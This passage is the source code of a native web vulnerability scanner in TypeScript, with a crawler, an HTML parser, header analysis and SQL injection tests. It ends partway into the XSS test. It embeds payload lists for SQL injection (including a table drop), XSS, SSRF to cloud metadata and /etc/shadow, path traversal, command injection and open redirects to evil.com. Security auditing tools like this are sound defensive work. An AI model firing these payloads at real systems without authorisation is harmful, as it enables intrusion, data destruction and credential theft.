/**
 * ============================================================================
 * NATIVE WEB VULNERABILITY SCANNER ENGINE
 * ============================================================================
 * 
 * 100% Self-Contained Implementation
 * NO external tools (No Nuclei, No ZAP, No Burp)
 * Uses native Node.js/Bun HTTP client with custom payload injection
 * 
 * Features:
 * - Custom HTTP/HTTPS client (no fetch wrapper)
 * - Web crawling and spidering
 * - HTML/JavaScript parsing for attack surface discovery
 * - SQL Injection detection (Error-based, Boolean-based, Time-based)
 * - XSS Detection (Reflected, Stored via pattern analysis)
 * - SSRF Detection (OOB validation)
 * - Path Traversal / LFI Detection
 * - Security Header Analysis
 * - Technology Stack Fingerprinting
 * - Form/Parameter Discovery
 * 
 * Author: Enterprise Security Audit Platform
 * Version: 1.0.0
 * ============================================================================
 */

import { EventEmitter } from 'events';
import { request as httpRequest, RequestOptions, IncomingMessage, Agent } from 'http';
import { request as httpsRequest } from 'https';
import { URL } from 'url';
import { lookup } from 'dns/promises';

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

export interface ScanTarget {
  url: string;
  method?: 'GET' | 'POST' | 'PUT' | 'DELETE' | 'PATCH';
  headers?: Record<string, string>;
  body?: string;
}

export interface VulnerabilityFinding {
  id: string;
  type: VulnType;
  severity: Severity;
  title: string;
  description: string;
  
  // Location details
  url: string;
  parameter?: string;
  httpMethod: string;
  
  // Evidence
  payload: string;
  evidence: string; // Response snippet showing vuln
  requestDetails: {
    url: string;
    method: string;
    headers: Record<string, string>;
    body?: string;
  };
  responseSnippet: string;
  
  // Classification
  confidence: number; // 0.0-1.0
  cvssScore?: number;
  cweId?: string;
  owaspCategory?: string;
  remediation?: string;
  references?: string[];
  
  // Verification status
  verified: boolean;
  falsePositiveRisk: 'low' | 'medium' | 'high';
  
  timestamp: Date;
}

export type VulnType = 
  | 'sqli_error'
  | 'sqli_boolean'
  | 'sqli_time'
  | 'xss_reflected'
  | 'xss_stored'
  | 'ssrf'
  | 'path_traversal'
  | 'lfi'
  | 'rfi'
  | 'command_injection'
  | 'open_redirect'
  | 'idor'
  | 'csrf'
  | 'info_disclosure'
  | 'security_misconfig'
  | 'missing_header';

export type Severity = 'critical' | 'high' | 'medium' | 'low' | 'info';

export interface CrawlResult {
  url: string;
  statusCode: number;
  contentType: string;
  links: string[];
  forms: FormDefinition[];
  parameters: ParameterDefinition[];
  technologies: string[];
  securityHeaders: SecurityHeaders;
  cookies: CookieDefinition[];
}

export interface FormDefinition {
  action: string;
  method: 'GET' | 'POST';
  fields: FormField[];
  id?: string;
  name?: string;
}

export interface FormField {
  name: string;
  type: string;
  value?: string;
  required?: boolean;
}

export interface ParameterDefinition {
  name: string;
  location: 'query' | 'path' | 'header' | 'cookie' | 'body';
  type: 'string' | 'number' | 'json' | 'unknown';
}

export interface SecurityHeaders {
  'strict-transport-security': boolean;
  'x-content-type-options': boolean;
  'x-frame-options': boolean;
  'x-xss-protection': boolean;
  'content-security-policy': boolean;
  'referrer-policy': boolean;
  'permissions-policy': boolean;
  'cross-origin-opener-policy': boolean;
  'cross-origin-resource-policy': boolean;
  'cache-control': boolean;
  raw: Record<string, string>;
}

export interface CookieDefinition {
  name: string;
  value: string;
  httpOnly: boolean;
  secure: boolean;
  sameSite: string;
  domain?: string;
  path?: string;
}

export interface WebScanConfig {
  /** Maximum URLs to crawl */
  maxUrls?: number;
  /** Maximum depth for crawling */
  maxDepth?: number;
  /** Request timeout in ms */
  timeout?: number;
  /** Delay between requests in ms */
  delay?: number;
  /** Whether to follow redirects */
  followRedirects?: boolean;
  /** User agent to use */
  userAgent?: string;
  /** Enable specific scan modules */
  enableSqli?: boolean;
  enableXss?: boolean;
  enableSsrf?: boolean;
  enablePathTraversal?: boolean;
  enableHeaderAnalysis?: boolean;
  /** Custom cookies */
  cookies?: Record<string, string>;
  /** Authentication credentials */
  auth?: { username: string; password: string };
  /** Scope restrictions */
  scope?: {
    allowedDomains?: string[];
    excludedPaths?: string[];
  };
}

// ============================================================================
// PAYLOAD DATABASES
// ============================================================================

/** SQL Injection Payloads */
const SQLI_PAYLOADS = [
  // Error-based payloads
  { payload: "'", type: 'error', severity: 'high' as Severity },
  { payload: '"', type: 'error', severity: 'high' as Severity },
  { payload: "' OR 1=1--", type: 'error', severity: 'critical' as Severity },
  { payload: "' OR '1'='1", type: 'error', severity: 'critical' as Severity },
  { payload: "1' OR '1'='1", type: 'error', severity: 'critical' as Severity },
  { payload: "') OR ('1'='1", type: 'error', severity: 'critical' as Severity },
  { payload: "1; DROP TABLE users--", type: 'error', severity: 'critical' as Severity },
  { payload: "' UNION SELECT NULL--", type: 'error', severity: 'high' as Severity },
  { payload: "' UNION SELECT NULL,NULL--", type: 'error', severity: 'high' as Severity },
  { payload: "1' HAVING 1=1--", type: 'error', severity: 'high' as Severity },
  { payload: "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--", type: 'error', severity: 'critical' as Severity },
  
  // Boolean-based payloads
  { payload: "' AND 1=1--", type: 'boolean', severity: 'high' as Severity },
  { payload: "' AND 1=2--", type: 'boolean', severity: 'high' as Severity },
  { payload: "' AND 'a'='a", type: 'boolean', severity: 'high' as Severity },
  { payload: "' AND 'a'='b", type: 'boolean', severity: 'high' as Severity },
  { payload: "1 AND 1=1", type: 'boolean', severity: 'high' as Severity },
  { payload: "1 AND 1=2", type: 'boolean', severity: 'high' as Severity },
  
  // Time-based payloads
  { payload: "'; WAITFOR DELAY '0:0:5'--", type: 'time', severity: 'critical' as Severity },
  { payload: "' AND SLEEP(5)--", type: 'time', severity: 'critical' as Severity },
  { payload: "' OR SLEEP(5)--", type: 'time', severity: 'critical' as Severity },
  { payload: "1); SELECT PG_SLEEP(5)--", type: 'time', severity: 'critical' as Severity },
  { payload: "1' || DBMS_PIPE.RECEIVE_MESSAGE('A',5)||'", type: 'time', severity: 'critical' as Severity },
];

/** XSS Payloads */
const XSS_PAYLOADS = [
  // Basic reflected XSS
  { payload: '<script>alert(1)</script>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<img src=x onerror=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<svg onload=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<body onload=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: 'javascript:alert(1)', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<iframe src="javascript:alert(1)">', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '"<script>alert(1)</script>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: "'-alert(1)-'", type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '`<script>alert(1)</script>`', type: 'reflected' as const, severity: 'high' as Severity },
  
  // Event handler based
  { payload: '<img src=1 onmouseover=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<input onfocus=alert(1) autofocus>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<marquee onstart=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<details open ontoggle=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  
  // Bypass attempts
  { payload: '<ScRiPt>alert(1)</ScRiPt>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<IMG SRC=x ONERROR=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<script/src=data:,alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '<svg/onload=alert(1)>', type: 'reflected' as const, severity: 'high' as Severity },
  { payload: '&#60;script&#62;alert(1)&#60;/script&#62;', type: 'reflected' as const, severity: 'high' as Severity },
];

/** SSRF Payloads */
const SSRF_PAYLOADS = [
  { payload: 'http://127.0.0.1', indicator: '127.0.0.1', severity: 'high' as Severity },
  { payload: 'http://localhost', indicator: 'localhost', severity: 'high' as Severity },
  { payload: 'http://[::1]', indicator: '[::1]', severity: 'high' as Severity },
  { payload: 'http://169.254.169.254/latest/meta-data/', indicator: 'meta-data', severity: 'critical' as Severity },
  { payload: 'file:///etc/passwd', indicator: 'root:', severity: 'critical' as Severity },
  { payload: 'file:///etc/shadow', indicator: 'root:', severity: 'critical' as Severity },
  { payload: 'http://0.0.0.0', indicator: '0.0.0.0', severity: 'high' as Severity },
  { payload: 'gopher://127.0.0.1:25', indicator: '220', severity: 'high' as Severity },
  { payload: 'dict://127.0.0.1:6379/INFO', indicator: 'redis_version', severity: 'high' as Severity },
  { payload: 'http://metadata.google.internal', indicator: 'google', severity: 'high' as Severity },
];

/** Path Traversal / LFI Payloads */
const PATH_TRAVERSAL_PAYLOADS = [
  { payload: '../../../etc/passwd', indicator: 'root:', severity: 'high' as Severity },
  { payload: '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts', indicator: '#', severity: 'high' as Severity },
  { payload: '....//....//....//etc/passwd', indicator: 'root:', severity: 'high' as Severity },
  { payload: '%2e%2e%2fetc%2fpasswd', indicator: 'root:', severity: 'high' as Severity },
  { payload: '%252e%252e%252fetc%252fpasswd', indicator: 'root:', severity: 'high' as Severity },
  { payload: '..%00/..%00/..%00/etc/passwd', indicator: 'root:', severity: 'high' as Severity },
  { payload: '/etc/passwd%00', indicator: 'root:', severity: 'high' as Severity },
  { payload: '....\/....\/....\/etc/passwd', indicator: 'root:', severity: 'high' as Severity },
  { payload: '../../../proc/self/environ', indicator: '=', severity: 'high' as Severity },
  { payload: '../../../var/log/apache2/error.log', indicator: '[error]', severity: 'medium' as Severity },
  { payload: '../../../../../../windows/win.ini', indicator: '[fonts]', severity: 'medium' as Severity },
  { payload: 'php://filter/read=convert.base64-encode/resource=index.php', indicator: 'base64', severity: 'high' as Severity },
  { payload: 'data://text/plain;base64,SSBsb3ZlIFBIUA==', indicator: 'I love PHP', severity: 'high' as Severity },
  { payload: 'expect://id', indicator: 'uid=', severity: 'critical' as Severity },
];

/** Command Injection Payloads */
const CMD_INJECTION_PAYLOADS = [
  { payload: '; whoami', indicators: ['root', 'www-data', 'apache'], severity: 'critical' as Severity },
  { payload: '| whoami', indicators: ['root', 'www-data', 'apache'], severity: 'critical' as Severity },
  { payload: '&& whoami', indicators: ['root', 'www-data', 'apache'], severity: 'critical' as Severity },
  { payload: '|| whoami', indicators: ['root', 'www-data', 'apache'], severity: 'critical' as Severity },
  { payload: '$(whoami)', indicators: ['root', 'www-data', 'apache'], severity: 'critical' as Severity },
  { payload: '`whoami`', indicators: ['root', 'www-data', 'apache'], severity: 'critical' as Severity },
  { payload: '; cat /etc/passwd', indicators: ['root:'], severity: 'critical' as Severity },
  { payload: '| id', indicators: ['uid='], severity: 'critical' as Severity },
  { payload: '; ping -c 10 127.0.0.1', indicators: ['bytes from'], severity: 'high' as Severity },
  { payload: '& nslookup test.com &', indicators: ['Address'], severity: 'high' as Severity },
];

/** Open Redirect Payloads */
const OPEN_REDIRECT_PAYLOADS = [
  { payload: '//evil.com', indicator: 'evil.com', severity: 'medium' as Severity },
  { payload: '/\\/evil.com', indicator: 'evil.com', severity: 'medium' as Severity },
  { payload: 'https://evil.com', indicator: 'evil.com', severity: 'medium' as Severity },
  { payload: '//google.com', indicator: 'google.com', severity: 'low' as Severity },
  { payload: '%2F%2Fevil.com', indicator: 'evil.com', severity: 'medium' as Severity },
  { payload: '\u002F\u002Fevil.com', indicator: 'evil.com', severity: 'medium' as Severity },
];

// ============================================================================
// ERROR PATTERNS FOR DETECTION
// ============================================================================

const SQL_ERROR_PATTERNS = [
  /SQL syntax.*MySQL/i,
  /Warning.*mysql_/i,
  /PostgreSQL.*ERROR/i,
  /Microsoft SQL Server.*error/i,
  /ORA-\d{5}/i,
  /SQLite.*error/i,
  /System\.Data\.SqlClient/i,
  /PSQLException/i,
  /Syntax error.*near/i,
  /unclosed quotation mark/i,
  /mysql_fetch_array\(\)/i,
  /valid MySQL result/i,
  /ODBC SQL Server Driver/i,
  /JDBC.*SQLException/i,
  /SQLite3::query/i,
  /pg_query\(\)/i,
  /Warning.*pg_/i,
  /Warning.*mysqli_/i,
  /Warning.*pdo_/i,
  /mssql_query\(\)/i,
  /mysql_num_rows\(\)/i,
  /Unclosed quotation/i,
  /SQLSTATE\[/i,
];

const XSS_INDICATORS = [
  /<script[^>]*>.*?<\/script>/is,
  /on(error|load|click|mouse|focus|blur|key|submit|change|input)[^=]*=/i,
  /javascript:/i,
  /expression\s*\(/i,
  /vbscript:/i,
  /data:\s*text\/html/i,
  /<iframe[^>]*src\s*=\s*["']?javascript:/i,
  /<svg[^>]*onload/i,
  /<img[^>]*onerror/i,
  /<body[^>]*onload/i,
];

// ============================================================================
// CUSTOM HTTP CLIENT
// ============================================================================

interface HttpResponse {
  status: number;
  statusText: string;
  headers: Record<string, string>;
  body: string;
  responseTime: number;
  redirectedUrl?: string;
}

class NativeHttpClient {
  private agent: Agent;
  private defaultTimeout: number;

  constructor(timeout: number = 30000) {
    this.agent = new Agent({
      keepAlive: true,
      maxSockets: 50,
      keepAliveMsecs: 30000,
    });
    this.defaultTimeout = timeout;
  }

  /**
   * Make HTTP/HTTPS request using native Node.js modules
   */
  async request(options: RequestOptions | string, body?: string): Promise<HttpResponse> {
    return new Promise((resolve, reject) => {
      const startTime = Date.now();
      
      // Parse URL if string provided
      let opts: RequestOptions;
      if (typeof options === 'string') {
        const parsedUrl = new URL(options);
        opts = {
          hostname: parsedUrl.hostname,
          port: parsedUrl.port || (parsedUrl.protocol === 'https:' ? 443 : 80),
          path: parsedUrl.pathname + parsedUrl.search,
          method: 'GET',
          headers: {},
          protocol: parsedUrl.protocol,
        };
      } else {
        opts = options;
      }

      // Set defaults
      opts.timeout = opts.timeout || this.defaultTimeout;
      opts.headers = opts.headers || {};

      // Choose http or https
      const requestFn = opts.protocol?.includes('https') ? httpsRequest : httpRequest;

      const req = requestFn(opts, (res: IncomingMessage) => {
        let data = '';
        
        res.on('data', (chunk) => {
          data += chunk.toString();
          
          // Limit response size
          if (data.length > 10 * 1024 * 1024) { // 10MB limit
            req.destroy(new Error('Response too large'));
          }
        });

        res.on('end', () => {
          resolve({
            status: res.statusCode || 0,
            statusText: res.statusMessage || '',
            headers: res.headers as Record<string, string>,
            body: data,
            responseTime: Date.now() - startTime,
            redirectedUrl: res.headers.location,
          });
        });
      });

      req.on('error', (err) => {
        reject(err);
      });

      req.on('timeout', () => {
        req.destroy(new Error('Request timeout'));
      });

      // Write body if present
      if (body) {
        req.write(body);
      }

      req.end();
    });
  }

  /**
   * GET request shorthand
   */
  async get(url: string, headers?: Record<string, string>): Promise<HttpResponse> {
    const parsedUrl = new URL(url);
    return this.request({
      hostname: parsedUrl.hostname,
      port: parsedUrl.port || (parsedUrl.protocol === 'https:' ? 443 : 80),
      path: parsedUrl.pathname + parsedUrl.search,
      method: 'GET',
      headers: {
        'User-Agent': 'SecAuditBot/1.0 (Security Audit Platform)',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        ...headers,
      },
    });
  }

  /**
   * POST request shorthand
   */
  async post(url: string, body: string, headers?: Record<string, string>): Promise<HttpResponse> {
    const parsedUrl = new URL(url);
    return this.request({
      hostname: parsedUrl.hostname,
      port: parsedUrl.port || (parsedUrl.protocol === 'https:' ? 443 : 80),
      path: parsedUrl.pathname + parsedUrl.search,
      method: 'POST',
      headers: {
        'User-Agent': 'SecAuditBot/1.0 (Security Audit Platform)',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Content-Length': Buffer.byteLength(body),
        ...headers,
      },
    }, body);
  }

  destroy(): void {
    this.agent.destroy();
  }
}

// ============================================================================
// HTML PARSER (Lightweight)
// ============================================================================

class LightweightHtmlParser {
  static parseForms(html: string, baseUrl: string): FormDefinition[] {
    const forms: FormDefinition[] = [];
    
    // Match form tags with their attributes
    const formRegex = /<form[^>]*>([\s\S]*?)<\/form>/gi;
    let formMatch;

    while ((formMatch = formRegex.exec(html)) !== null) {
      const formTag = formMatch[0];
      const formBody = formMatch[1];
      
      // Extract form attributes
      const actionMatch = formTag.match(/action=["']([^"']*)["']/i);
      const methodMatch = formTag.match(/method=["']?((?:GET|POST)["'])?/i);
      const idMatch = formTag.match(/id=["']([^"']*)["']/i);
      const nameMatch = formTag.match(/name=["']([^"']*)["']/i);

      // Extract input fields
      const fields: FormField[] = [];
      const fieldRegex = /<(?:input|textarea|select|button)[^>]*>/gi;
      let fieldMatch;

      while ((fieldMatch = fieldRegex.exec(formBody)) !== null) {
        const fieldTag = fieldMatch[0];
        const fieldName = fieldTag.match(/name=["']([^"']*)["']/i);
        const fieldType = fieldTag.match(/type=["']([^"']*)["']/i);
        const fieldValue = fieldTag.match(/value=["']([^"']*)["']/i);

        if (fieldName && fieldName[1]) {
          fields.push({
            name: fieldName[1],
            type: fieldType ? fieldType[1] : 'text',
            value: fieldValue ? fieldValue[1] : undefined,
          });
        }
      }

      forms.push({
        action: actionMatch ? this.resolveUrl(actionMatch[1], baseUrl) : baseUrl,
        method: (methodMatch ? methodMatch[1].toUpperCase() : 'GET') as 'GET' | 'POST',
        fields,
        id: idMatch ? idMatch[1] : undefined,
        name: nameMatch ? nameMatch[1] : undefined,
      });
    }

    return forms;
  }

  static parseLinks(html: string, baseUrl: string): string[] {
    const links: Set<string> = new Set();
    
    // Match href attributes
    const hrefRegex = /href=["']([^"']+)["']/gi;
    let match;

    while ((match = hrefRegex.exec(html)) !== null) {
      const href = match[1];
      
      // Skip javascript:, mailto:, tel:, # anchors
      if (!href.match(/^(javascript|mailto|tel|#|data):/i)) {
        links.add(this.resolveUrl(href, baseUrl));
      }
    }

    // Match src attributes (for potential navigation)
    const srcRegex = /src=["']([^"']+)["']/gi;
    while ((match = srcRegex.exec(html)) !== null) {
      const src = match[1];
      if (src.match(/\.(htm|html|php|asp|aspx|jsp)$/i)) {
        links.add(this.resolveUrl(src, baseUrl));
      }
    }

    return Array.from(links);
  }

  static extractParameters(url: string): ParameterDefinition[] {
    const params: ParameterDefinition[] = [];
    
    try {
      const parsedUrl = new URL(url);
      
      for (const [key] of parsedUrl.searchParams.entries()) {
        params.push({
          name: key,
          location: 'query',
          type: 'string',
        });
      }
    } catch {
      // Invalid URL
    }

    return params;
  }

  static detectTechnologies(headers: Record<string, string>, html: string): string[] {
    const techs: string[] = [];

    // Server header
    const server = headers['server']?.toLowerCase() || '';
    if (server.includes('apache')) techs.push('Apache');
    if (server.includes('nginx')) techs.push('nginx');
    if (server.includes('iis')) techs.push('IIS');
    if (server.includes('cloudflare')) techs.push('Cloudflare');

    // X-Powered-By header
    const poweredBy = headers['x-powered-by']?.toLowerCase() || '';
    if (poweredBy.includes('express')) techs.push('Express.js');
    if (poweredBy.includes('php')) techs.push('PHP');
    if (poweredBy.includes('asp.net')) techs.push('ASP.NET');
    if (poweredBy.includes('next.js')) techs.push('Next.js');

    // HTML meta tags
    if (html.includes('wp-content')) techs.push('WordPress');
    if (html.includes('woocommerce')) techs.push('WooCommerce');
    if (html.includes('react')) techs.push('React');
    if (html.includes('angular')) techs.push('Angular');
    if (html.includes('vue')) techs.push('Vue.js');
    if (html.includes('jquery')) techs.push('jQuery');
    if (html.includes('bootstrap')) techs.push('Bootstrap');
    if (html.includes('laravel')) techs.push('Laravel');
    if (html.includes('django')) techs.push('Django');
    if (html.includes('rails')) techs.push('Ruby on Rails');
    if (html.includes('drupal')) techs.push('Drupal');
    if (html.includes('joomla')) techs.push('Joomla');

    // Script sources
    const scriptRegex = /src=["']([^"']*?(?:jquery|react|angular|vue|bootstrap)[^"']*)["']/gi;
    let scriptMatch;
    while ((scriptMatch = scriptRegex.exec(html)) !== null) {
      const lib = scriptMatch[1].match(/(jquery|react|angular|vue|bootstrap)/i);
      if (lib && !techs.some(t => t.toLowerCase().includes(lib[1].toLowerCase()))) {
        techs.push(lib[1].charAt(0).toUpperCase() + lib[1].slice(1));
      }
    }

    return [...new Set(techs)];
  }

  static analyzeSecurityHeaders(headers: Record<string, string>): SecurityHeaders {
    const h = Object.keys(headers).reduce((acc, key) => {
      acc[key.toLowerCase()] = headers[key];
      return acc;
    }, {} as Record<string, string>);

    return {
      'strict-transport-security': !!h['strict-transport-security'],
      'x-content-type-options': !!h['x-content-type-options'],
      'x-frame-options': !!h['x-frame-options'],
      'x-xss-protection': !!h['x-xss-protection'],
      'content-security-policy': !!h['content-security-policy'],
      'referrer-policy': !!h['referrer-policy'],
      'permissions-policy': !!h['permissions-policy'] || !!h['feature-policy'],
      'cross-origin-opener-policy': !!h['cross-origin-opener-policy'],
      'cross-origin-resource-policy': !!h['cross-origin-resource-policy'],
      'cache-control': !!h['cache-control'],
      raw: h,
    };
  }

  static parseCookies(headers: Record<string, string>): CookieDefinition[] {
    const cookies: CookieDefinition[] = [];
    const setCookieHeaders = headers['set-cookie'];

    if (!setCookieHeaders) return cookies;

    const cookieArray = Array.isArray(setCookieHeaders) ? setCookieHeaders : [setCookieHeaders];

    for (const cookieStr of cookieArray) {
      const parts = cookieStr.split(';');
      const [nameValue, ...attrs] = parts;
      const [name, value] = nameValue.split('=');

      const cookie: CookieDefinition = {
        name: name?.trim(),
        value: value?.trim(),
        httpOnly: attrs.some(a => a.trim().toLowerCase() === 'httponly'),
        secure: attrs.some(a => a.trim().toLowerCase() === 'secure'),
        sameSite: attrs.find(a => a.trim().toLowerCase().startsWith('samesite'))
          ?.split('=')[1]?.trim() || 'None',
      };

      cookies.push(cookie);
    }

    return cookies;
  }

  private static resolveUrl(url: string, base: string): string {
    try {
      return new URL(url, base).href;
    } catch {
      return url;
    }
  }
}

// ============================================================================
// MAIN WEB SCANNER CLASS
// ============================================================================

export class NativeWebScanner extends EventEmitter {
  private config: Required<WebScanConfig>;
  private httpClient: NativeHttpClient;
  private isRunning: boolean = false;
  private isCancelled: boolean = false;
  private visitedUrls: Set<string> = new Set();
  private findings: VulnerabilityFinding[] = [];
  private crawlResults: Map<string, CrawlResult> = new Map();

  constructor(config: WebScanConfig = {}) {
    super();
    this.config = {
      maxUrls: config.maxUrls ?? 100,
      maxDepth: config.maxDepth ?? 3,
      timeout: config.timeout ?? 15000,
      delay: config.delay ?? 100,
      followRedirects: config.followRedirects ?? true,
      userAgent: config.userAgent ?? 'SecAuditBot/1.0 (Security Audit Platform)',
      enableSqli: config.enableSqli ?? true,
      enableXss: config.enableXss ?? true,
      enableSsrf: config.enableSsrf ?? true,
      enablePathTraversal: config.enablePathTraversal ?? true,
      enableHeaderAnalysis: config.enableHeaderAnalysis ?? true,
      cookies: config.cookies ?? {},
      scope: config.scope ?? {},
    };

    this.httpClient = new NativeHttpClient(this.config.timeout);
  }

  /**
   * Generate unique finding ID
   */
  private generateId(): string {
    return `vuln-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
  }

  /**
   * Check if URL is within scope
   */
  private isInScope(url: string): boolean {
    try {
      const parsedUrl = new URL(url);
      const hostname = parsedUrl.hostname;

      // Check allowed domains
      if (this.config.scope.allowedDomains?.length) {
        const allowed = this.config.scope.allowedDomains.some(
          domain => hostname === domain || hostname.endsWith(`.${domain}`)
        );
        if (!allowed) return false;
      }

      // Check excluded paths
      if (this.config.scope.excludedPaths?.length) {
        const excluded = this.config.scope.excludedPaths.some(
          path => parsedUrl.pathname.startsWith(path)
        );
        if (excluded) return false;
      }

      return true;
    } catch {
      return false;
    }
  }

  /**
   * Crawl a single URL and extract information
   */
  private async crawlUrl(url: string, depth: number = 0): Promise<CrawlResult | null> {
    if (this.isCancelled || !this.isInScope(url) || this.visitedUrls.has(url)) {
      return null;
    }

    this.visitedUrls.add(url);
    this.emit('crawl-start', { url, depth });

    try {
      const response = await this.httpClient.get(url);

      const result: CrawlResult = {
        url,
        statusCode: response.status,
        contentType: response.headers['content-type'] || '',
        links: [],
        forms: [],
        parameters: [],
        technologies: [],
        securityHeaders: {} as SecurityHeaders,
        cookies: [],
      };

      // Only parse HTML responses
      if (response.headers['content-type']?.includes('text/html')) {
        result.links = LightweightHtmlParser.parseLinks(response.body, url);
        result.forms = LightweightHtmlParser.parseForms(response.body, url);
        result.parameters = LightweightHtmlParser.extractParameters(url);
        result.technologies = LightweightHtmlParser.detectTechnologies(response.headers, response.body);
      }

      result.securityHeaders = LightweightHtmlParser.analyzeSecurityHeaders(response.headers);
      result.cookies = LightweightHtmlParser.parseCookies(response.headers);

      this.crawlResults.set(url, result);
      this.emit('crawl-complete', result);

      return result;

    } catch (error) {
      this.emit('crawl-error', { url, error });
      return null;
    }
  }

  /**
   * Recursive crawl with depth control
   */
  private async crawlRecursive(startUrl: string): Promise<void> {
    const queue: Array<{ url: string; depth: number }> = [{ url: startUrl, depth: 0 }];

    while (queue.length > 0 && !this.isCancelled && this.visitedUrls.size < this.config.maxUrls) {
      const { url, depth } = queue.shift()!;

      if (depth > this.config.maxDepth) continue;

      const result = await this.crawlUrl(url, depth);
      
      if (result && depth < this.config.maxDepth) {
        // Add discovered links to queue
        for (const link of result.links.slice(0, 20)) { // Limit links per page
          if (!this.visitedUrls.has(link) && this.isInScope(link)) {
            queue.push({ url: link, depth: depth + 1 });
          }
        }
      }

      // Add delay between requests
      if (queue.length > 0 && this.config.delay > 0) {
        await new Promise(r => setTimeout(r, this.config.delay));
      }

      this.emit('crawl-progress', {
        visited: this.visitedUrls.size,
        maxUrls: this.config.maxUrls,
        currentUrl: url,
      });
    }
  }

  // ==========================================================================
  // VULNERABILITY DETECTION METHODS
  // ==========================================================================

  /**
   * Test for SQL Injection vulnerabilities
   */
  private async testSqlInjection(url: string, param: string): Promise<VulnerabilityFinding[]> {
    const findings: VulnerabilityFinding[] = [];
    
    if (!this.config.enableSqli) return findings;

    try {
      const parsedUrl = new URL(url);
      const originalValue = parsedUrl.searchParams.get(param) || '';

      for (const { payload, type, severity } of SQLI_PAYLOADS) {
        if (this.isCancelled) break;

        parsedUrl.searchParams.set(param, payload);
        const testUrl = parsedUrl.toString();

        const startTime = Date.now();
        let response: HttpResponse;

        // For time-based, measure response time
        if (type === 'time') {
          response = await this.httpClient.request(testUrl);
          const elapsed = Date.now() - startTime;
          
          // If response took significantly longer than normal (>3 seconds), likely vulnerable
          if (elapsed >= 4000) {
            findings.push({
              id: this.generateId(),
              type: `sqli_${type}`,
              severity,
              title: `Time-Based SQL Injection in '${param}'`,
              description: `Time-based SQL injection detected. The server responded in ${elapsed}ms when injected with time-delay payload, indicating the injection was executed.`,
              url,
              parameter: param,
              httpMethod: 'GET',
              payload,
              evidence: `Response time: ${elapsed}ms (baseline ~${this.config.timeout}ms)`,
              requestDetails: { url: testUrl, method: 'GET', headers: {} },
              responseSnippet: `Status: ${response.status}, Time: ${elapsed}ms`,
              confidence: 0.85,
              cweId: 'CWE-89',
              owaspCategory: 'A03:2021-Injection',
              remediation: 'Use parameterized queries or prepared statements. Validate and sanitize all user inputs.',
              references: ['https://owasp.org/www-community/attacks/SQL_Injection'],
              verified: true,
              falsePositiveRisk: 'low',
              timestamp: new Date(),
            });
          }
        } else {
          response = await this.httpClient.request(testUrl);
          
          // Check for SQL error messages in response
          for (const pattern of SQL_ERROR_PATTERNS) {
            if (pattern.test(response.body)) {
              findings.push({
                id: this.generateId(),
                type: `sqli_${type}`,
                severity,
                title: `${type.charAt(0).toUpperCase() + type.slice(1)} SQL Injection in '${param}'`,
                description: `SQL injection vulnerability detected via ${type}-based technique. Database error message leaked in response.`,
                url,
                parameter: param,
                httpMethod: 'GET',
                payload,
                evidence: response.body.substring(0, 500),
                requestDetails: { url: testUrl, method: 'GET', headers: {} },
                responseSnippet: response.body.substring(0, 500),
                confidence: type === 'error' ? 0.95 : 0.75,
                cvssScore: severity === 'critical' ? 9.8 : 7.5,
                cweId: 'CWE-89',
                owaspCategory: 'A03:2021-Injection',
                remediation: 'Implement parameterized queries. Use ORM frameworks. Apply input validation.',
                references: ['https://owasp.org/www-community/attacks/SQL_Injection', 'https://cwe.mitre.org/data/definitions/89.html'],
                verified: type === 'error',
                falsePositiveRisk: type === 'error' ? 'low' : 'medium',
                timestamp: new Date(),
              });
              
              break; // One finding per payload is enough
            }
          }

          // For boolean-based, compare response sizes
          if (type === 'boolean' && findings.length === 0) {
            // Get baseline response
            const baseline = await this.httpClient.get(url);
            
            // Test TRUE condition
            const trueUrl = new URL(url);
            trueUrl.searchParams.set(param, `${originalValue}' AND 1=1--`);
            const trueResp = await this.httpClient.get(trueUrl.toString());
            
            // Test FALSE condition
            const falseUrl = new URL(url);
            falseUrl.searchParams.set(param, `${originalValue}' AND 1=2--`);
            const falseResp = await this.httpClient.get(falseUrl.toString());

            // If responses differ significantly, might be injectable
            const sizeDiff = Math.abs(trueResp.body.length - falseResp.body.length);
            if (sizeDiff > 100) {
              findings.push({
                id: this.generateId(),
                type: 'sqli_boolean',
                severity: 'high',
                title: `Boolean-Based Blind SQL Injection in '${param}'`,
                description: 'Potential blind SQL injection detected. Different responses observed for TRUE vs FALSE conditions.',
                url,
                parameter: param,
                httpMethod: 'GET',
                payload,
                evidence: `TRUE response size: ${trueResp.body.length}, FALSE response size: ${falseResp.body.length}`,
                requestDetails: { url: testUrl, method: 'GET', headers: {} },
                responseSnippet: `Size difference: ${sizeDiff} bytes`,
                confidence: 0.65,
                cweId: 'CWE-89',
                owaspCategory: 'A03:2021-Injection',
                remediation: 'Use parameterized queries. Implement WAF rules.',
                verified: false,
                falsePositiveRisk: 'high',
                timestamp: new Date(),
              });
            }
          }
        }

        // Add delay between requests
        if (this.config.delay > 0) {
          await new Promise(r => setTimeout(r, this.config.delay));
        }
      }

      // Restore original value
      parsedUrl.searchParams.set(param, originalValue);

    } catch (error) {
      this.emit('scan-error', { url, param, error, phase: 'sqli' });
    }

    return findings;
  }

  /**
   * Test for Cross-Site Scripting (XSS) vulnerabilities
   */
  private async testXss(url: string, param: string): Promise<VulnerabilityFinding[]> {
